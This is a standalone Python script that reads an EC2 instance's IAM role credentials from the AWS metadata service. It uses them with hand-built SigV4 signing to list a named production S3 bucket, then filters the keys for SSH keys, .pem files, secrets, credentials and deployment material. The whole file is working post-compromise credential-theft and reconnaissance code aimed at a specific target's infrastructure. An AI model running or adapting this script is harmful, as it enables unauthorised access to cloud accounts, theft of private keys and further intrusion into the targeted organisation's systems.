#!/usr/bin/env python3
import json, hashlib, hmac, datetime, urllib.request, urllib.parse

def imds(path, tok):
    req = urllib.request.Request('http://169.254.169.254/latest' + path, headers={'X-aws-ec2-metadata-token': tok})
    return urllib.request.urlopen(req, timeout=5).read().decode()

tok_req = urllib.request.Request('http://169.254.169.254/latest/api/token', method='PUT',
                                 headers={'X-aws-ec2-metadata-token-ttl-seconds': '600'})
tok = urllib.request.urlopen(tok_req, timeout=5).read().decode().strip()
role = imds('/meta-data/iam/security-credentials/', tok).strip().splitlines()[0]
cr = json.loads(imds('/meta-data/iam/security-credentials/' + role, tok))
AK, SK, ST = cr['AccessKeyId'], cr['SecretAccessKey'], cr['Token']
print('ROLE', role, AK[:8])

def _s(k, m): return hmac.new(k, m.encode(), hashlib.sha256).digest()

def get(host, path_q):
    url = 'https://' + host + path_q
    u = urllib.parse.urlsplit(url)
    now = datetime.datetime.utcnow()
    amzdate = now.strftime('%Y%m%dT%H%M%SZ'); ds = now.strftime('%Y%m%d')
    ph = hashlib.sha256(b'').hexdigest()
    hdrs = {'host': u.netloc, 'x-amz-content-sha256': ph, 'x-amz-date': amzdate, 'x-amz-security-token': ST}
    qp = sorted(urllib.parse.parse_qsl(u.query, keep_blank_values=True))
    cq = '&'.join(urllib.parse.quote(k, safe='-_.~') + '=' + urllib.parse.quote(v, safe='-_.~') for k, v in qp)
    shl = sorted(hdrs); ch = ''.join(h + ':' + hdrs[h].strip() + '\n' for h in shl); signed = ';'.join(shl)
    creq = '\n'.join(['GET', u.path or '/', cq, ch, signed, ph])
    scope = '%s/eu-west-1/s3/aws4_request' % ds
    sts = '\n'.join(['AWS4-HMAC-SHA256', amzdate, scope, hashlib.sha256(creq.encode()).hexdigest()])
    k = _s(('AWS4' + SK).encode(), ds); k = _s(k, 'eu-west-1'); k = _s(k, 's3'); k = _s(k, 'aws4_request')
    sig = hmac.new(k, sts.encode(), hashlib.sha256).hexdigest()
    auth = 'AWS4-HMAC-SHA256 Credential=%s/%s, SignedHeaders=%s, Signature=%s' % (AK, scope, signed, sig)
    req = urllib.request.Request(url, headers={'Host': u.netloc, 'X-Amz-Date': amzdate, 'X-Amz-Content-Sha256': ph,
                                               'X-Amz-Security-Token': ST, 'Authorization': auth})
    try:
        r = urllib.request.urlopen(req, timeout=15)
        return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()

import re
bucket = 'wellbeing-deployments-production'
host = bucket + '.s3.eu-west-1.amazonaws.com'
path = '/?list-type=2&max-keys=1000'
keys = []
for page in range(6):
    st, body = get(host, path)
    if st != 200:
        print('LIST', st, body[:200]); break
    b = body.decode('utf8', 'replace')
    ks = re.findall(r'<Key>(.*?)</Key>', b)
    keys += ks
    print('PAGE', page, st, 'n', len(ks), 'trunc', '<IsTruncated>true' in b)
    m = re.search(r'<NextContinuationToken>(.*?)</NextContinuationToken>', b)
    if not m or '<IsTruncated>true' not in b: break
    path = '/?list-type=2&max-keys=1000&continuation-token=' + urllib.parse.quote(m.group(1), safe='')
print('TOTAL', len(keys))
interesting = [k for k in keys if re.search(r'(ssh|\.pem|id_rsa|id_ed25519|key|secret|cred|deploy|ansible|bless|authorized)', k, re.I)]
print('INTERESTING', len(interesting))
for k in interesting[:120]: print('  I', k)
for k in keys[:40]: print('  K', k)
